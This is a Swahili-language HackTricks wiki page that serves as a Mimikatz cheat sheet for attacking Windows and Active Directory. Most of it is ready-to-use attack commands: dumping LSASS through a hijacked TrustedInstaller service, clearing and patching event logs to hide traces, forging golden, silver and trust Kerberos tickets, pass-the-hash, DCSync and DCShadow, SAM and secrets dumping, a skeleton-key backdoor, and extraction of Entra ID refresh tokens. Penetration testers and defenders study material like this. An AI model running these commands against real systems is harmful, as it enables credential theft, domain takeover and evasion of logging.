# Mimikatz

{{#include ../../banners/hacktricks-training.md}}


**Ukurasa huu umetokana na ukurasa wa [adsecurity.org](https://adsecurity.org/?page_id=1821)**. Angalia ukurasa asili kwa maelezo zaidi!<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="lm-and-clear-text-in-memory"></span>LM na maandishi wazi kwenye kumbukumbu

Kuanzia Windows 8.1 na Windows Server 2012 R2 na kuendelea, hatua muhimu zimechukuliwa kulinda dhidi ya wizi wa vitambulisho:

- **Hashi za LM na manenosiri ya maandishi wazi** hazihifadhiwi tena kwenye kumbukumbu ili kuimarisha usalama. Mpangilio mahususi wa sajili, _HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest "UseLogonCredential"_ , lazima usanidiwe kwa thamani ya DWORD ya `0` ili kuzima Uthibitishaji wa Digest na kuhakikisha kuwa manenosiri ya "maandishi wazi" hayahifadhiwi kwenye akiba ya LSASS.

- **Ulinzi wa LSA** umeanzishwa ili kukinga mchakato wa Local Security Authority (LSA) dhidi ya usomaji wa kumbukumbu na uingizaji wa msimbo bila idhini. Hili hufanikishwa kwa kutambua LSASS kama mchakato uliolindwa. Kuwasha Ulinzi wa LSA kunahusisha:
  1. Kurekebisha sajili katika _HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Lsa_ kwa kuweka `RunAsPPL` kuwa `dword:00000001`.
  2. Kutumia Kipengee cha Sera ya Kikundi (GPO) kinachotekeleza mabadiliko haya ya sajili kwenye vifaa vinavyodhibitiwa.

Licha ya ulinzi huu, zana kama Mimikatz zinaweza kukwepa Ulinzi wa LSA kwa kutumia viendeshi mahususi, ingawa kuna uwezekano vitendo hivyo vitaandikwa kwenye kumbukumbu za matukio.

Kwenye vituo vya kazi vya kisasa, hili ni muhimu zaidi kwa sababu **Credential Guard huwashwa kwa chaguomsingi kwenye mifumo mingi ya Windows 11 22H2+ na Windows Server 2025 iliyojiunga na kikoa na ambayo si DC**, huku **LSASS-as-PPL ikiwashwa kwa chaguomsingi kwenye usakinishaji mpya wa Windows 11 22H2+**. Kwa vitendo, hii inamaanisha kuwa `sekurlsa::logonpasswords` mara nyingi hutoa taarifa chache kuliko ilivyotarajiwa katika mbinu za zamani, na waendeshaji wanazidi kuelekeza juhudi zao kwenye **minidump za nje ya mtandao**, **utoaji wa funguo za Kerberos (`sekurlsa::ekeys`)**, au **moduli zinazolenga CloudAP/PRT**. Kwa upande wa ulinzi, angalia [ulinzi wa vitambulisho vya Windows](credentials-protections.md).

### <span class="translation-source-anchor" id="counteracting-sedebugprivilege-removal"></span>Kukabiliana na kuondolewa kwa SeDebugPrivilege

Kwa kawaida wasimamizi huwa na SeDebugPrivilege, inayowawezesha kutatua hitilafu za programu. Ruhusa hii inaweza kuzuiwa ili kuzuia utupaji wa kumbukumbu bila idhini, mbinu inayotumiwa sana na washambuliaji kutoa vitambulisho kutoka kwenye kumbukumbu. Hata hivyo, hata ruhusa hii ikiondolewa, akaunti ya TrustedInstaller bado inaweza kutupa kumbukumbu kwa kutumia usanidi maalum wa huduma:

```bash
sc config TrustedInstaller binPath= "C:\\Users\\Public\\procdump64.exe -accepteula -ma lsass.exe C:\\Users\\Public\\lsass.dmp"
sc start TrustedInstaller
```

Hii huruhusu kutupa kumbukumbu ya `lsass.exe` kwenye faili, ambayo inaweza kisha kuchanganuliwa kwenye mfumo mwingine ili kutoa vitambulisho:

```
# privilege::debug
# sekurlsa::minidump lsass.dmp
# sekurlsa::logonpasswords
```

## <span class="translation-source-anchor" id="mimikatz-options"></span>Chaguo za Mimikatz

Kuharibu kumbukumbu za matukio katika Mimikatz kunahusisha vitendo viwili vikuu: kufuta kumbukumbu za matukio na kuweka kiraka kwenye huduma ya Event ili kuzuia kurekodiwa kwa matukio mapya. Hapa chini kuna amri za kutekeleza vitendo hivi:

#### <span class="translation-source-anchor" id="clearing-event-logs"></span>Kufuta Kumbukumbu za Matukio

Mimikatz hutoa amri ya `event::clear`. Hii huita API ya Windows ya kufuta kumbukumbu ya matukio kwa kumbukumbu ya kawaida iliyochaguliwa. Chaguomsingi ni `Security`; `/log:` huchagua kumbukumbu nyingine, na mtumiaji anayetekeleza amri lazima awe na ruhusa ya kuifuta. Hii si sawa na `event::drop`, ambayo hujaribu kuzuia rekodi mpya kuandikwa.<sup>[[4]](#references)</sup>

```bash
mimikatz "event::clear /log:Security" exit
```

#### <span class="translation-source-anchor" id="experimental-feature-patching-the-event-service"></span>Kipengele cha Majaribio: Kuweka Viraka kwenye Huduma ya Matukio

- **Amri**: `event::drop`
- Amri hii ya majaribio imeundwa kubadilisha jinsi Huduma ya Kurekodi Matukio inavyofanya kazi, na kwa ufanisi kuizuia kurekodi matukio mapya.
- Mfano: `mimikatz "privilege::debug" "event::drop" exit`

- Amri ya `privilege::debug` huhakikisha kuwa Mimikatz inafanya kazi ikiwa na ruhusa zinazohitajika za kurekebisha huduma za mfumo.
- Kisha amri ya `event::drop` huweka kiraka kwenye huduma ya Kurekodi Matukio.

### <span class="translation-source-anchor" id="kerberos-ticket-attacks"></span>Mashambulizi ya Tiketi za Kerberos

Tumia amri zilizo hapa chini kama vikumbusho vya haraka vya sintaksia. Kurasa maalum za [tiketi za dhahabu](../active-directory-methodology/golden-ticket.md), [tiketi za fedha](../active-directory-methodology/silver-ticket.md), [tiketi za almasi](../active-directory-methodology/diamond-ticket.md), na [over-pass-the-hash / pass-the-key](../active-directory-methodology/over-pass-the-hash-pass-the-key.md) zina maelezo ya sasa kuhusu AES/PAC/opsec.

### <span class="translation-source-anchor" id="golden-ticket-creation"></span>Kuunda Tiketi ya Dhahabu

Tiketi ya Dhahabu huruhusu kujifanya mtumiaji mwingine ili kupata ufikiaji wa kikoa kizima. Amri na vigezo muhimu:

- Amri: `kerberos::golden`
- Parameters:
  - `/domain`: Jina la kikoa.
  - `/sid`: Kitambulisho cha Usalama (SID) cha kikoa.
  - `/user`: Jina la mtumiaji wa kujifanya.
  - `/krbtgt`: Hashi ya NTLM ya akaunti ya huduma ya KDC ya kikoa.
  - `/ptt`: Huingiza tiketi moja kwa moja kwenye kumbukumbu.
  - `/ticket`: Huhifadhi tiketi kwa matumizi ya baadaye.

Example:

```bash
mimikatz "kerberos::golden /user:admin /domain:example.com /sid:S-1-5-21-123456789-123456789-123456789 /krbtgt:ntlmhash /ptt" exit
```

### <span class="translation-source-anchor" id="silver-ticket-creation"></span>Kuunda Tiketi ya Fedha

Tiketi za Fedha hutoa ufikiaji wa huduma mahususi. Amri na vigezo muhimu:

- Amri: Inafanana na Tiketi ya Dhahabu lakini hulenga huduma mahususi.
- Parameters:
  - `/service`: Huduma inayolengwa (kwa mfano, cifs, http).
  - Vigezo vingine vinafanana na vya Tiketi ya Dhahabu.

Example:

```bash
mimikatz "kerberos::golden /user:user /domain:example.com /sid:S-1-5-21-123456789-123456789-123456789 /target:service.example.com /service:cifs /rc4:ntlmhash /ptt" exit
```

### <span class="translation-source-anchor" id="trust-ticket-creation"></span>Kuunda Tiketi ya Uaminifu

Tiketi za uaminifu hutumika kufikia rasilimali katika vikoa mbalimbali kwa kutumia uhusiano wa uaminifu. Amri na vigezo muhimu:

- Amri: Inafanana na Golden Ticket, lakini kwa uhusiano wa uaminifu.
- Parameters:
  - `/target`: FQDN ya kikoa lengwa.
  - `/rc4`: Hashi ya NTLM ya akaunti ya uaminifu.

Example:

```bash
mimikatz "kerberos::golden /domain:child.example.com /sid:S-1-5-21-123456789-123456789-123456789 /sids:S-1-5-21-987654321-987654321-987654321-519 /rc4:ntlmhash /user:admin /service:krbtgt /target:parent.example.com /ptt" exit
```

### <span class="translation-source-anchor" id="additional-kerberos-commands"></span>Amri Nyingine za Kerberos

- **Kuorodhesha Tiketi**:

  - Amri: `kerberos::list`
  - Huorodhesha tiketi zote za Kerberos za kipindi cha sasa cha mtumiaji.

- **Kupitisha Akiba**: `kerberos::ptc` husoma faili ya MIT/Heimdal `.ccache`, **siyo** faili ya `.kirbi`. Weka njia ya faili kama hoja ya nafasi: `mimikatz "kerberos::ptc C:\Temp\user.ccache" exit`.<sup>[[5]](#references)</sup>

- **Kupitisha Tiketi**: `kerberos::ptt` husoma faili ya `.kirbi` au saraka yenye faili za aina hiyo. Pia hupokea njia ya faili kama hoja ya nafasi, si `/ticket:`: `mimikatz "kerberos::ptt C:\Temp\ticket.kirbi" exit`. Tazama [Kupitisha Tiketi](../active-directory-methodology/pass-the-ticket.md) kwa mtiririko mpana zaidi wa kazi.<sup>[[6]](#references)</sup>

- **Kufuta Tiketi**:
  - Amri: `kerberos::purge`
  - Huondoa tiketi zote za Kerberos kwenye kipindi.
  - Ni muhimu kabla ya kutumia amri za kuchezea tiketi ili kuepuka migongano.

### <span class="translation-source-anchor" id="over-pass-the-hash--pass-the-key"></span>Kupitisha Hashi / Kupitisha Ufunguo

Ikiwa `RC4` imezimwa au si ya kutegemewa, Mimikatz inaweza kuweka **funguo za Kerberos za AES128/AES256** kwenye kipindi cha sasa cha kuingia badala ya kutumia hashi ya NT pekee. Kwa kawaida, hii inafaa zaidi kwa vikoa vya kisasa kuliko kuichukulia `sekurlsa::pth` kama ya NTLM pekee.<sup>[[1]](#references)</sup>

```bash
mimikatz "privilege::debug" "sekurlsa::ekeys" exit
mimikatz "sekurlsa::pth /user:svc_sql /domain:corp.local /aes256:<AES256_HEX> /run:powershell.exe" exit
mimikatz "sekurlsa::pth /user:administrator /domain:corp.local /ntlm:<NT_HASH> /impersonate" exit
```

`/impersonate` hutumia tena mchakato wa sasa badala ya kufungua koni mpya, jambo linalofaa unapotaka kutekeleza mara moja amri kama `lsadump::dcsync` katika muktadha huohuo.

### <span class="translation-source-anchor" id="active-directory-tampering"></span>Uchezaji wa Saraka Amilifu

- **DCShadow**: Fanya mashine ifanye kazi kwa muda kama DC ili kuchezea vitu vya AD. Tazama [DCShadow](../active-directory-methodology/dcshadow.md).

  - `mimikatz "lsadump::dcshadow /object:targetObject /attribute:attributeName /value:newValue" exit`

- **DCSync**: Jifanye kuwa DC ili kuomba data ya nywila. Tazama [DCSync](../active-directory-methodology/dcsync.md).
  - `mimikatz "lsadump::dcsync /user:targetUser /domain:targetDomain" exit`

### <span class="translation-source-anchor" id="credential-access"></span>Upatikanaji wa Vitambulisho

- **LSADUMP::LSA**: Toa vitambulisho kutoka LSA.

  - `mimikatz "lsadump::lsa /inject" exit`

- **LSADUMP::NetSync**: Jifanya kuwa DC kwa kutumia data ya nenosiri la akaunti ya kompyuta.

  - _Hakuna amri mahususi ya NetSync iliyotolewa katika muktadha asilia._

- **LSADUMP::SAM**: Fikia hifadhidata ya SAM ya ndani.

  - `mimikatz "lsadump::sam" exit`

- **LSADUMP::Secrets**: Fafanua siri zilizohifadhiwa kwenye sajili.

  - `mimikatz "lsadump::secrets" exit`

- **LSADUMP::SetNTLM**: Weka heshi mpya ya NTLM kwa mtumiaji.

  - `mimikatz "lsadump::setntlm /user:targetUser /ntlm:newNtlmHash" exit`

- **LSADUMP::Trust**: Pata maelezo ya uthibitishaji wa uaminifu.
  - `mimikatz "lsadump::trust" exit`

### <span class="translation-source-anchor" id="cloud-credentials--entra-id"></span>Vitambulisho vya wingu / Entra ID

Kwenye wapangishi wa **Entra ID** au **waliojiunga na mseto** , `sekurlsa::cloudap` inaweza kufichua data ya **Tokeni ya Msingi ya Kuonyesha Upya (PRT)** iliyohifadhiwa kwenye akiba kutoka LSASS. `ProofOfPossesionKey.KeyValue` yake ni blobu ya ufunguo wa kipindi iliyolindwa na DPAPI, si ufunguo ambao tayari umefafanuliwa.<sup>[[7]](#references)[[8]](#references)</sup> Ili kutumia `/unprotect`, endesha `dpapi::cloudapkd` kama `SYSTEM` (kwa mfano, `token::elevate` kutoka kipindi cha Mimikatz kilichoinuliwa), au kwanza jaza akiba ya funguo ya Mimikatz kwa `sekurlsa::dpapi`. `privilege::debug` pekee haibadilishi muktadha wa mpigaji wa DPAPI.<sup>[[8]](#references)</sup>

```bash
mimikatz "privilege::debug" "sekurlsa::cloudap" "token::elevate" "dpapi::cloudapkd /keyvalue:<KEYVALUE> /unprotect" exit
mimikatz "dpapi::cloudapkd /context:<CONTEXT> /derivedkey:<DERIVED_KEY> /prt:<PRT>" exit
```

Nakili **inayolingana** `Context` na `Derived Key` kutoka amri ya kwanza hadi ya pili; Mimikatz hutengeneza muktadha mpya ikiwa hakuna uliotolewa. Hata kwa ufunguo unaolindwa na TPM, Mimikatz inaweza kupata ufunguo wa kutia sahihi kwa kutumia TPM kwenye kifaa asilia. Si lazima ufunguo ulio wazi usafirishwe, lakini matokeo ya ufunguo uliotokana yaliyofaulu yanaweza kutia sahihi kwenye kidakuzi cha kivinjari.<sup>[[7]](#references)</sup>

Mfuatano wa PRT pekee hautoshi kwa sababu Microsoft Entra huhitaji uthibitisho wa umiliki wa ufunguo wa kipindi unaohusishwa.<sup>[[9]](#references)</sup> Tazama [urejeshaji wa ufunguo wa DPAPI](../windows-local-privilege-escalation/dpapi-extracting-passwords.md) kwa chaguo nyingine za ufunguo mkuu na [Pitisha PRT](https://cloud.hacktricks.wiki/en/pentesting-cloud/azure-security/az-lateral-movement-cloud-on-prem/pass-the-prt.html) kwa mnyororo wa upande wa wingu.

### <span class="translation-source-anchor" id="miscellaneous"></span>Mengineyo

- **MISC::Skeleton**: Ingiza mlango wa nyuma kwenye LSASS kwenye DC.
  - `mimikatz "privilege::debug" "misc::skeleton" exit`

### <span class="translation-source-anchor" id="privilege-escalation"></span>Kupandisha Haki za Ufikiaji

- **PRIVILEGE::Backup**: Pata haki za kuhifadhi nakala.

  - `mimikatz "privilege::backup" exit`

- **PRIVILEGE::Debug**: Pata mapendeleo ya utatuzi.
  - `mimikatz "privilege::debug" exit`

### <span class="translation-source-anchor" id="credential-dumping"></span>Utupaji wa Vitambulisho

- **SEKURLSA::LogonPasswords**: Onyesha vitambulisho vya watumiaji walioingia.

  - `mimikatz "sekurlsa::logonpasswords" exit`

- **SEKURLSA::Tickets**: Toa tiketi za Kerberos kutoka kwenye kumbukumbu.
  - `mimikatz "sekurlsa::tickets /export" exit`

### <span class="translation-source-anchor" id="sid-and-token-manipulation"></span>Udanganyifu wa SID na Tokeni

- **SID::add/modify**: Badilisha SID na SIDHistory.

  - Ongeza: `mimikatz "sid::add /user:targetUser /sid:newSid" exit`
  - Rekebisha: _Hakuna amri mahususi ya kurekebisha katika muktadha wa awali._

- **TOKEN::Elevate**: Jifanya kuwa tokeni.
  - `mimikatz "token::elevate /domainadmin" exit`

### <span class="translation-source-anchor" id="terminal-services"></span>Huduma za Kituo cha Mwisho

- **TS::MultiRDP**: Ruhusu vipindi vingi vya RDP.

  - `mimikatz "ts::multirdp" exit`

- **TS::Sessions**: Orodhesha vipindi vya TS/RDP.
  - _Hakuna amri mahususi iliyotolewa kwa TS::Sessions katika muktadha wa awali._

### <span class="translation-source-anchor" id="vault"></span>Msimbo wa siri

- Toa nywila kutoka kwenye Windows Vault.
  - `mimikatz "vault::cred /patch" exit`




## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Zana za Wadukuzi – moduli za Mimikatz](https://tools.thehacker.recipes/mimikatz/modules/)
- [2] [Synacktiv – WHFB na Entra ID: Karibu kwenye mtiririko wako mpya wa akiba](https://www.synacktiv.com/en/publications/whfb-and-entra-id-say-hello-to-your-new-cache-flow)
- [3] [Marejeleo ya amri za Mimikatz](https://adsecurity.org/?page_id=1821)
- [4] [Msimbo chanzo wa moduli ya matukio ya Mimikatz](https://github.com/gentilkiwi/mimikatz/blob/master/mimikatz/modules/kuhl_m_event.c)
- [5] [Msimbo chanzo wa moduli ya ccache ya Mimikatz](https://github.com/gentilkiwi/mimikatz/blob/master/mimikatz/modules/kerberos/kuhl_m_kerberos_ccache.c)
- [6] [Msimbo chanzo wa moduli ya Kerberos ya Mimikatz](https://github.com/gentilkiwi/mimikatz/blob/master/mimikatz/modules/kerberos/kuhl_m_kerberos.c)
- [7] [Utekelezaji wa CloudAP DPAPI wa Mimikatz](https://github.com/gentilkiwi/mimikatz/blob/master/mimikatz/modules/dpapi/packages/kuhl_m_dpapi_cloudap.c)
- [8] [Kuchunguza zaidi Tokeni ya Msingi ya Kuonyesha upya](https://dirkjanm.io/digging-further-into-the-primary-refresh-token/)
- [9] [Ulinzi wa Tokeni ya Msingi ya Kuonyesha upya ya Microsoft Entra](https://learn.microsoft.com/en-us/entra/identity/devices/concept-primary-refresh-token)
{{#include ../../banners/hacktricks-training.md}}
